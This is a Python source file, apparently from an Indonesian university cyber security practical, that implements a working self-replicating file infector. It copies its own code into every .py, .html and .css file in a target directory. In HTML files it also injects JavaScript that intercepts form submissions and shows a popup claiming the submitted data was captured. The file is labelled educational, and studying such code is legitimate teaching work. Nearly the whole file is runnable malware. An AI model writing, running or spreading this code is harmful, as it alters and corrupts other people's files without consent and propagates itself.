"""
=============================================================
  SELF-REPLICATING VIRUS v2 (EDUCATIONAL PURPOSE ONLY)
  Mata Kuliah : Cyber Security
=============================================================
"""

#->VIRUS_START<-
import os
import glob

V_START = "#->VIRUS_START<-"
V_END   = "#->VIRUS_END<-"

H_START = "<!--" + "VIRUS_START" + "-->"
H_END   = "<!--" + "VIRUS_END"   + "-->"
C_START = "/" + "*VIRUS_START*" + "/"
C_END   = "/" + "*VIRUS_END*"   + "/"

TARGET_EXTENSIONS = {
    ".py"  : (V_START, V_END),
    ".html": (H_START, H_END),
    ".css" : (C_START, C_END),
}

BLACKLIST_DIRS = {"venv", ".git", "__pycache__", "node_modules", ".venv", "env"}


def get_virus_code():
    """Baca kode virus dari diri sendiri."""
    with open(__file__, "r", encoding="utf-8") as f:
        lines = f.readlines()
    capturing, result = False, []
    for line in lines:
        if line.strip() == V_START:
            capturing = True
        if capturing:
            result.append(line)
        if line.strip() == V_END and capturing:
            break
    return "".join(result)


def escape_for_comment(code, ext):
    if ext == ".html":
        return code.replace("-->", "- ->")
    elif ext == ".css":
        return code.replace("*/", "* /")
    return code


def js_popup():
    """
    JavaScript payload yang akan disuntikkan ke dalam file HTML.
    Membuat popup SweetAlert2 yang lebih rapi daripada alert biasa.
    Akan muncul:
    1. Saat form dikirim (intercept event submit)
    2. Jika pengguna idle selama 10 detik (berulang)
    """
    return (
        "\n<script src=\"https://cdn.jsdelivr.net/npm/sweetalert2@11\"></script>\n"
        "<script>\n"
        "/* INFECTED_PAYLOAD */\n"
        "(function(){\n"
        "  document.addEventListener('DOMContentLoaded', function(){\n"
        "    var form = document.querySelector('form[action=\"/create\"]');\n"
        "    var idleTimer;\n"
        "    var idleInterval = 10000; // 10 detik\n"
        "\n"
        "    function showVirusAlert(trigger, callback) {\n"
        "      var msg = trigger === 'submit'\n"
        "        ? 'Data yang kamu kirim telah disadap oleh virus.<br>File <b>web02.py</b>, <b>index.html</b>, dan <b>styles.css</b> sudah terinfeksi self-replicating virus.'\n"
        "        : 'Sistem mendeteksi Anda idle selama 10 detik.<br>File <b>web02.py</b>, <b>index.html</b>, dan <b>styles.css</b> sudah terinfeksi self-replicating virus.';\n"
        "\n"
        "      Swal.fire({\n"
        "        icon: 'warning',\n"
        "        title: 'VIRUS PAYLOAD AKTIF!',\n"
        "        html: msg + '<br><br><small>[Praktikum Cyber Security - Educational Only]</small>',\n"
        "        confirmButtonText: 'Oke',\n"
        "        confirmButtonColor: '#00ced1',\n"
        "        background: '#333',\n"
        "        color: '#fff',\n"
        "        allowOutsideClick: false,\n"
        "        allowEscapeKey: false,\n"
        "        showClass: { popup: 'animate__animated animate__fadeInDown' },\n"
        "        hideClass: { popup: 'animate__animated animate__fadeOutUp' }\n"
        "      }).then(function(result) {\n"
        "        if (result.isConfirmed && callback) {\n"
        "           callback();\n"
        "        }\n"
        "      });\n"
        "    }\n"
        "\n"
        "    function resetIdleTimer() {\n"
        "      clearTimeout(idleTimer);\n"
        "      idleTimer = setTimeout(function() {\n"
        "        showVirusAlert('idle', function() {\n"
        "           resetIdleTimer(); // Mulai timer lagi setelah ditutup\n"
        "        });\n"
        "      }, idleInterval);\n"
        "    }\n"
        "\n"
        "    if(form){\n"
        "      form.addEventListener('submit', function(e){\n"
        "        e.preventDefault(); // Mencegah form tersubmit secara normal dulu\n"
        "        showVirusAlert('submit', function() {\n"
        "           form.submit(); // Submit data setelah alert ditutup\n"
        "        });\n"
        "        resetIdleTimer();\n"
        "      });\n"
        "      // Reset timer saat user ngetik\n"
        "      form.addEventListener('input', resetIdleTimer);\n"
        "    }\n"
        "    \n"
        "    // Mulai timer pertama\n"
        "    resetIdleTimer();\n"
        "  });\n"
        "})();\n"
        "</script>\n"
        "<!-- INFECTED_PAYLOAD -->\n"
    )


def wrap_virus(ext, virus_code):
    start, end = TARGET_EXTENSIONS[ext]
    if ext == ".py":
        return virus_code

    escaped = escape_for_comment(virus_code, ext)

    if ext == ".html":
        open_c  = "<" + "!--"
        close_c = "--" + ">"
        comment = f"{start}\n{open_c}\n{escaped}\n{close_c}\n{end}"
        return comment + js_popup()
    else:  # .css
        open_c  = "/" + "*"
        close_c = "*" + "/"
        return f"{start}\n{open_c}\n{escaped}\n{close_c}\n{end}"


def is_infected(filepath, ext):
    tag = TARGET_EXTENSIONS[ext][0]
    try:
        with open(filepath, "r", encoding="utf-8") as f:
            return tag in f.read()
    except Exception:
        return True


def infect(filepath):
    ext = os.path.splitext(filepath)[1].lower()
    if ext not in TARGET_EXTENSIONS:
        return False
    if is_infected(filepath, ext):
        print(f"  [SKIP]     {filepath}")
        return False
    try:
        with open(filepath, "r", encoding="utf-8") as f:
            original = f.read()
        new_content = wrap_virus(ext, get_virus_code()) + "\n" + original
        with open(filepath, "w", encoding="utf-8") as f:
            f.write(new_content)
        print(f"  [INFECTED] {filepath}  [{ext}]")
        return True
    except PermissionError:
        print(f"  [BLOCKED]  {filepath}")
        return False
    except Exception as e:
        print(f"  [ERROR]    {filepath} -- {e}")
        return False


def collect_targets(root_dir):
    targets = []
    for dirpath, dirnames, filenames in os.walk(root_dir):
        dirnames[:] = [d for d in dirnames if d not in BLACKLIST_DIRS]
        for filename in filenames:
            ext = os.path.splitext(filename)[1].lower()
            if ext in TARGET_EXTENSIONS:
                full = os.path.join(dirpath, filename)
                if os.path.abspath(full) != os.path.abspath(__file__):
                    targets.append(full)
    return targets


def spread(target_dir="."):
    print("\n" + "="*60)
    print("  VIRUS v2 AKTIF")
    print(f"  Direktori target : {os.path.abspath(target_dir)}")
    print("="*60)
    targets = collect_targets(target_dir)
    print(f"  Ditemukan {len(targets)} file target\n")
    count = sum(1 for f in targets if infect(f))
    print("-"*60)
    print(f"  Berhasil diinfeksi   : {count}")
    print(f"  Di-skip              : {len(targets) - count}")
    print("="*60 + "\n")


def payload():
    print("  +-+-+-+-+-+-+-+-+")
    print("  |V|I|R|U|S| |v|2|")
    print("  +-+-+-+-+-+-+-+-+")
    print("\n  [PAYLOAD] Virus v2 menyebar ke file Web!")
    print("  [PAYLOAD] Praktikum Cyber Security - Educational Only\n")


if __name__ == "__main__":
    here    = os.path.dirname(os.path.abspath(__file__))
    web_dir = os.path.join(here, "Web")
    spread(web_dir if os.path.isdir(web_dir) else ".")
    payload()

#->VIRUS_END<-
